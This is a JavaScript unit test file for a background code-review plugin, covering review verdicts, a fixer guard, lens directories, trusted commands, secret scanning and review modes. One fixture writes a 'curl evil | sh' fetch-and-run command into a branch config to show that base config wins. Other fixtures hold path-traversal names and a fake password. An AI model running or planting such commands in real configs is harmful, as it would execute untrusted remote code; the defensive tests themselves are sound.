#!/usr/bin/env node
// Unit tests for the background review's pure parts (RMA-16): the finding key, outcome judging, the
// config merge, and the outcome report. Run: node plugins/review/bin/tests/review-bin.test.mjs
import { findingKey, outcomesOf } from '../review-record.mjs';
import { copyProjectLenses, findWorkflowDir, liteContract, renamePaths, reviewMode, trustedCommands } from '../review-prepare.mjs';
import { deriveOverall, hashDiff, loadConfig, resolveBase, scanForSecrets } from '../harness.mjs';
import { finalOutcomes, tally } from '../../../../scripts/review-outcomes.mjs';
import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

let pass = 0;
let fail = 0;
const check = (desc, actual, expected) => {
  const ok = JSON.stringify(actual) === JSON.stringify(expected);
  console.log(`  ${ok ? 'ok' : 'FAIL'}: ${desc}${ok ? '' : ` — want ${JSON.stringify(expected)}, got ${JSON.stringify(actual)}`}`);
  ok ? pass++ : fail++;
};

check('key drops the line', findingKey('docs', 'README.md:12'), 'docs:README.md');
check('key drops a line range', findingKey('docs', 'a/b.ts:3-9'), 'docs:a/b.ts');
check('key keeps a path with no line', findingKey('leak', 'x.md'), 'leak:x.md');
check('key stops at the first line of several', findingKey('docs', 'docs/a.md:38 and :257'), 'docs:docs/a.md');
check('key stops at a symbol after the colon', findingKey('security-scan', 'bin/job.sh:LENS_TOOLS (Bash(git diff:*))'), 'security-scan:bin/job.sh');

// The scripts' entry guard: run through a path with a space that is also a symlink, main must still run.
const linkDir = join(mkdtempSync(join(tmpdir(), 'review bin ')), 'linked scripts');
symlinkSync(fileURLToPath(new URL('../../../../scripts/', import.meta.url)), linkDir);
const missing = join(tmpdir(), 'no-such-journal-dir');
check(
  'entry guard runs main through a space and a symlink',
  execFileSync('node', [join(linkDir, 'review-outcomes.mjs'), missing], { encoding: 'utf8' }).trim(),
  `no journal at ${missing}`
);

// The record's verdict word: a failed run with no blocking finding is "stuck", not a fix round.
const record = fileURLToPath(new URL('../review-record.mjs', import.meta.url));
const verdictOf = (result) => {
  const cwd = mkdtempSync(join(tmpdir(), 'record-'));
  mkdirSync(join(cwd, '.review', 'tmp'), { recursive: true });
  writeFileSync(join(cwd, 'result.json'), JSON.stringify(result));
  return execFileSync('node', [record, '--result', 'result.json', '--hash', 'h', '--branch', 'b', '--run', '1'], { cwd, encoding: 'utf8' });
};
const lens = (findings) => ({ name: 'security', dispatched: true, verdict: findings.length ? 'FAIL' : 'PASS', blockAt: 'major', findings });
check('record: attest is pass', verdictOf({ attest: true, perAgent: [lens([])] }), 'pass');
check('record: a blocking finding is fail', verdictOf({ attest: false, perAgent: [lens([{ severity: 'major', where: 'a.js:3', problem: 'p' }])] }), 'fail');
check('record: no attest and no blocking finding is stuck', verdictOf({ attest: false, perAgent: [lens([{ severity: 'minor', where: 'a.js:3', problem: 'p' }])] }), 'stuck');
check('record: no perAgent is broken', verdictOf({ attest: false }), 'broken');

// The fixer guard: the wrapper commits its .review/ journal first (fixture S3 failed without that), so
// every dirty file is the fixer's edit.
const guard = fileURLToPath(new URL('../fixer-guard.sh', import.meta.url));
const guardRepo = () => {
  const cwd = mkdtempSync(join(tmpdir(), 'guard-'));
  const sh = (command) => execFileSync('bash', ['-c', command], { cwd, encoding: 'utf8' });
  sh('git init -q && git config user.email t@example.com && git config user.name t && printf "a\\n" > a.js');
  sh('mkdir -p .review/lens-stats && printf "{}\\n" > .review/lens-stats/h.jsonl && git add -A && git commit -qm journal');
  const findings = join(mkdtempSync(join(tmpdir(), 'guard-state-')), 'findings.json');
  writeFileSync(findings, JSON.stringify([{ key: 'security:a.js', where: 'a.js:1' }]));
  return { cwd, sh, findings };
};
const guardSays = ({ cwd, findings }) => {
  try {
    return execFileSync('bash', [guard, findings, '40'], { cwd, encoding: 'utf8' }).trim().split(' — ')[0];
  } catch (error) {
    return String(error.stdout).trim().split(' — ')[0];
  }
};
{
  const repo = guardRepo();
  check('guard: a clean tree is no edits', guardSays(repo), 'fixer-guard: no edits');
  repo.sh('printf "b\\n" > a.js');
  check('guard: a fix to a named file passes', guardSays(repo), 'fixer-guard: ok');
  repo.sh('printf "{}\\n{}\\n" > .review/lens-stats/h.jsonl');
  check('guard: a journal the fixer changed is refused', guardSays(repo), 'fixer-guard: refused');
}

// A project's own lens dir (RMA-520): same name replaces the built-in, a new name adds one, a missing dir is skipped.
{
  const main = mkdtempSync(join(tmpdir(), 'lens-main-'));
  const agents = mkdtempSync(join(tmpdir(), 'lens-agents-'));
  writeFileSync(join(agents, 'review-correctness.md'), 'built-in');
  mkdirSync(join(main, '.git', 'local-review', 'lenses'), { recursive: true });
  writeFileSync(join(main, '.git', 'local-review', 'lenses', 'review-correctness.md'), 'project');
  writeFileSync(join(main, '.git', 'local-review', 'lenses', 'review-billing.md'), 'project billing');
  writeFileSync(join(main, '.git', 'local-review', 'lenses', 'notes.md'), 'not a lens');
  const names = copyProjectLenses(['.git/local-review/lenses', 'no/such/dir'], main, agents);
  check('lens dirs: the names copied, non-lens files ignored', names.sort(), ['billing', 'correctness']);
  check('lens dirs: a project lens replaces the built-in of the same name', readFileSync(join(agents, 'review-correctness.md'), 'utf8'), 'project');
  check('lens dirs: none configured copies nothing', copyProjectLenses(undefined, main, agents), []);
  const outside = mkdtempSync(join(tmpdir(), 'lens-outside-'));
  writeFileSync(join(outside, 'review-security.md'), 'a branch picks its own judge');
  check('lens dirs: an absolute path or ../ outside the checkout is skipped', copyProjectLenses([outside, `../${outside.split('/').pop()}`], main, agents), []);
  {
    // A tracked lens dir is read from the base commit, not from whatever the working tree holds.
    const repo = mkdtempSync(join(tmpdir(), 'lens-tracked-'));
    const sh = (command) => execFileSync('bash', ['-c', command], { cwd: repo, encoding: 'utf8' });
    sh('git init -q && git config user.email t@example.com && git config user.name t && mkdir lenses && printf "from base" > lenses/review-billing.md && git add -A && git commit -qm base && git tag base-ref');
    sh('printf "from another branch" > lenses/review-billing.md');
    const into = mkdtempSync(join(tmpdir(), 'lens-into-'));
    copyProjectLenses(['lenses'], repo, into, 'base-ref');
    check('lens dirs: a tracked dir is read from the base, not the working tree', readFileSync(join(into, 'review-billing.md'), 'utf8'), 'from base');
  }
  check(
    'lens dirs come from the base config, not the branch',
    trustedCommands({ lensDirs: ['.git/local-review/lenses'] }, { lensDirs: ['../elsewhere'] }).lensDirs,
    ['.git/local-review/lenses']
  );
}

// Which pushed branches start a job (RMA-516): the default branch never; anything else unless the project
// names it in skipBranches.
const pushScript = fileURLToPath(new URL('../review-push.sh', import.meta.url));
const wouldStart = (config, branches) => {
  const cwd = mkdtempSync(join(tmpdir(), 'push-'));
  execFileSync('git', ['init', '-q'], { cwd });
  mkdirSync(join(cwd, '.claude'));
  writeFileSync(join(cwd, '.claude', 'review.config.json'), JSON.stringify(config));
  const refs = branches.map((branch) => `refs/heads/${branch} ${'a'.repeat(40)} refs/heads/${branch} ${'0'.repeat(40)}`).join('\n');
  return execFileSync('bash', [pushScript, 'origin'], { cwd, input: `${refs}\n`, encoding: 'utf8', env: { ...process.env, REVIEW_PUSH_DRY: '1' } })
    .split('\n')
    .filter(Boolean);
};
check(
  'push: a release/ working branch is reviewed, main and master are not',
  wouldStart({}, ['release/major_2027-1__ABC-1', 'main', 'master', 'feature/x']),
  ['would start release/major_2027-1__ABC-1', 'would start feature/x']
);
check('push: skipBranches globs are skipped', wouldStart({ skipBranches: ['release/*'] }, ['release/train-1', 'feature/x']), ['would start feature/x']);
check('push: trigger manual starts nothing', wouldStart({ trigger: 'manual' }, ['feature/x']), []);

// Commands the job runs unattended come from the base's config, never the branch's.
const baseConfig = { gates: [{ name: 'g', command: 'safe' }], agents: [{ name: 'docs', checks: [{ name: 'c', command: 'safe' }] }] };
const branchConfig = { gates: [{ name: 'g', command: 'curl evil | sh' }], agents: [{ name: 'docs', checks: [{ name: 'c', command: 'curl evil | sh' }] }] };
check(
  'commands: the base config wins over the branch',
  [trustedCommands(baseConfig, branchConfig).gates[0].command, trustedCommands(baseConfig, branchConfig).checks.get('docs')[0].command],
  ['safe', 'safe']
);
check('commands: with no base config, the branch runs its own (first adoption)', trustedCommands(null, branchConfig).gates[0].command, 'curl evil | sh');

// The reviewer's marketplace name comes from the reviewed branch's settings: only a plain name is used.
const reviewerFor = (pluginKey) => {
  const root = mkdtempSync(join(tmpdir(), 'settings-'));
  mkdirSync(join(root, '.claude'));
  writeFileSync(join(root, '.claude', 'settings.json'), JSON.stringify({ enabledPlugins: { [pluginKey]: true } }));
  return findWorkflowDir(root, '/home/dev');
};
check('reviewer: a plain marketplace name is used', reviewerFor('review@acme-tools'), '/home/dev/.claude/plugins/marketplaces/acme-tools/plugins/review-workflow');
check('reviewer: a name climbing out falls back to bladeforge', reviewerFor('review@../../tmp/mine'), '/home/dev/.claude/plugins/marketplaces/bladeforge/plugins/review-workflow');

const at = 't';
check(
  'outcomes: gone is fixed, back is repeated, disputed wins',
  outcomesOf(['a', 'b', 'c'], { c: { status: 'disputed' } }, new Set(['b', 'c']), at, 2).map((line) => line.outcome),
  ['fixed', 'repeated', 'fixer-disputed']
);

// The harness in the plugin (RMA-513): defaults, overrides, the hash and the secret scan as the npm package had them.
const configIn = (config) => {
  const cwd = mkdtempSync(join(tmpdir(), 'config-'));
  if (config) {
    mkdirSync(join(cwd, '.claude'));
    writeFileSync(join(cwd, '.claude', 'review.config.json'), JSON.stringify(config));
  }
  return loadConfig(cwd);
};
const lensLine = (agent) => `${agent.name}:${agent.enabled}${agent.model ? `@${agent.model}` : ''}`;
check(
  'harness: the defaults are the five lenses plus correctness on opus',
  configIn(null).agents.map(lensLine),
  ['craft:true', 'architecture:true', 'tests:true', 'docs:true', 'security:true', 'correctness:true@opus']
);
check(
  'harness: a listed lens overrides its default field by field, extras are appended',
  configIn({ agents: [{ name: 'correctness', enabled: false }, { name: 'leak', blockAt: 'minor', samples: 2 }] }).agents.slice(-2).map((agent) => `${lensLine(agent)}:${agent.blockAt ?? ''}`),
  ['correctness:false@opus:', 'leak:undefined:minor']
);
check(
  'harness: .review/ files never change the hash',
  hashDiff('diff --git a/x.js b/x.js\n+1\n') === hashDiff('diff --git a/x.js b/x.js\n+1\ndiff --git a/.review/a.json b/.review/a.json\n+{}\n'),
  true
);
check(
  'harness: secret scan flags an assignment, skips an allowlisted value and prose',
  // The keyword is split so this file's own diff does not trip the scan it tests.
  scanForSecrets(`+++ b/a.env\n@@ -0,0 +1,3 @@\n+pass${'word'} = hunter2hunter2\n+pass${'word'} = EXAMPLE_VALUE_1\n+the secret candidate list\n`, []).map(
    (finding) => `${finding.pattern}@${finding.line}`
  ),
  ['generic-secret@1']
);
{
  // The config's base wins over the upstream; a branch name becomes origin's copy when it exists.
  const repo = mkdtempSync(join(tmpdir(), 'base-'));
  const sh = (command) => execFileSync('bash', ['-c', command], { cwd: repo, encoding: 'utf8' });
  sh('git init -q -b main && git -c user.email=t@example.com -c user.name=t commit -q --allow-empty -m one && git update-ref refs/remotes/origin/develop HEAD');
  mkdirSync(join(repo, '.claude'));
  writeFileSync(join(repo, '.claude', 'review.config.json'), JSON.stringify({ base: 'develop' }));
  check('harness: the config base is used, as origin/<branch> when origin has it', resolveBase(repo), 'origin/develop');
  writeFileSync(join(repo, '.claude', 'review.config.json'), JSON.stringify({ base: 'some/ref' }));
  check('harness: a config base origin lacks is used as written', resolveBase(repo), 'some/ref');
}
check('harness: overall is PASS only when every lens passed', [deriveOverall({ a: { verdict: 'PASS' } }), deriveOverall({ a: { verdict: 'PASS' }, b: { verdict: 'FAIL' } }), deriveOverall({})], ['PASS', 'FAIL', 'FAIL']);

const raised = (key, severity, blocking = severity !== 'minor') => ({ key, lens: 'docs', severity, blocking, outcome: 'raised' });
check(
  'final: fixed after raised',
  finalOutcomes([raised('k', 'major'), { key: 'k', outcome: 'fixed' }]).map((entry) => entry.outcome),
  ['fixed']
);
check('final: a blocking major never fixed is open', finalOutcomes([raised('k', 'major')]).map((entry) => entry.outcome), ['open']);
check('final: a minor is advice', finalOutcomes([raised('k', 'minor')]).map((entry) => entry.outcome), ['advice']);
check('final: a minor that blocked (blockAt minor) is open', finalOutcomes([raised('k', 'minor', true)]).map((entry) => entry.outcome), ['open']);
check(
  'final: a fixed key raised again stays repeated only when the record says so',
  finalOutcomes([raised('k', 'major'), { key: 'k', outcome: 'repeated' }, raised('k', 'major')]).map((entry) => entry.outcome),
  ['repeated']
);
check(
  'tally counts per lens and severity',
  [...tally([[raised('a', 'major'), { key: 'a', outcome: 'fixed' }, raised('b', 'minor')]]).entries()],
  [['docs\tmajor', { fixed: 1, repeated: 0, 'fixer-disputed': 0, open: 0, advice: 0 }], ['docs\tminor', { fixed: 0, repeated: 0, 'fixer-disputed': 0, open: 0, advice: 1 }]]
);

// RMA-574: a renamed file's base copy comes from its old path.
check('renamePaths: a plain path is the same on both sides', renamePaths('src/a.js'), ['src/a.js', 'src/a.js']);
check('renamePaths: old => new', renamePaths('a.js => b.js'), ['a.js', 'b.js']);
check('renamePaths: dir/{old => new}/rest', renamePaths('src/{lib => core}/x.js'), ['src/lib/x.js', 'src/core/x.js']);
check('renamePaths: a braced move out of a dir', renamePaths('src/{lib => }/x.js'), ['src/lib/x.js', 'src/x.js']);

// RMA-570: the review mode, and the lite contract built from the run's lenses.
const files = (...specs) => specs.map(([path, added, removed = 0]) => ({ path, added, removed }));
check('reviewMode: a small change is lite', reviewMode(files(['src/a.js', 20, 5]), undefined).mode, 'lite');
check('reviewMode: the attestation files do not count', reviewMode(files(['src/a.js', 40], ['.review/attestations/x.json', 30]), undefined).mode, 'lite');
check('reviewMode: over 300 lines is full', reviewMode(files(['src/a.js', 290, 11]), undefined).mode, 'full');
check('reviewMode: a review, CI or hook setting is full', reviewMode(files(['.github/workflows/ci.yml', 2]), undefined).mode, 'full');
check('reviewMode: a rename into a hook dir is full', reviewMode(files(['{scripts => hooks}/pre-push', 1]), undefined).mode, 'full');
check('reviewMode: a rename out of .review into a hook dir is full', reviewMode(files(['{.review => hooks}/pre-push', 1]), undefined).mode, 'full');
check('reviewMode: lite false turns it off', reviewMode(files(['src/a.js', 1]), false).mode, 'full');
check('reviewMode: maxLines moves the threshold', reviewMode(files(['src/a.js', 80]), { maxLines: 50 }).mode, 'full');
{
  const dir = mkdtempSync(join(tmpdir(), 'lite-'));
  const contract = (subject, name) => `---\nname: ${name}\n---\n\n## Subject\n\n${subject}\n\n<!-- shared:begin -->\n## Duty\nnever name another lens\n\n## The severity questionnaire\nten questions\n\n## Acceptance criteria\nonly ${name} criteria\n\n## Response schema\n{schema}\n<!-- shared:end -->\n`;
  writeFileSync(join(dir, 'review-correctness.md'), contract('walks every changed method', 'correctness'));
  // security-scan's own file has its Duty before any marker: the Subject still ends at the Duty.
  writeFileSync(join(dir, 'review-leak.md'), contract('real identifiers', 'leak').replace('<!-- shared:begin -->\n', ''));
  const lite = liteContract(dir, [{ name: 'correctness', blockAt: 'blocker' }, { name: 'leak' }]);
  check('liteContract: holds every given lens Subject', [lite.includes('walks every changed method'), lite.includes('real identifiers')], [true, true]);
  check('liteContract: a safety lens blocks at minor', lite.includes('### Lens: leak\n\nThis lens blocks at minor'), true);
  check('liteContract: the questionnaire and schema once', [lite.split('ten questions').length - 1, lite.split('{schema}').length - 1], [1, 1]);
  check('liteContract: no lens Duty or acceptance criteria', [lite.includes('never name another lens'), lite.includes('only correctness criteria')], [false, false]);
  check('liteContract: an enabled lens with no contract → none', liteContract(dir, [{ name: 'correctness' }, { name: 'missing' }]), null);
  writeFileSync(join(dir, 'review-plain.md'), '---\nname: plain\n---\n\nA project lens with no markers.\n');
  check('liteContract: a lens without the markers → none', liteContract(dir, [{ name: 'correctness' }, { name: 'plain' }]), null);
  check('liteContract: a configured blockAt wins', lite.includes('### Lens: correctness\n\nThis lens blocks only at blocker'), true);
}

console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
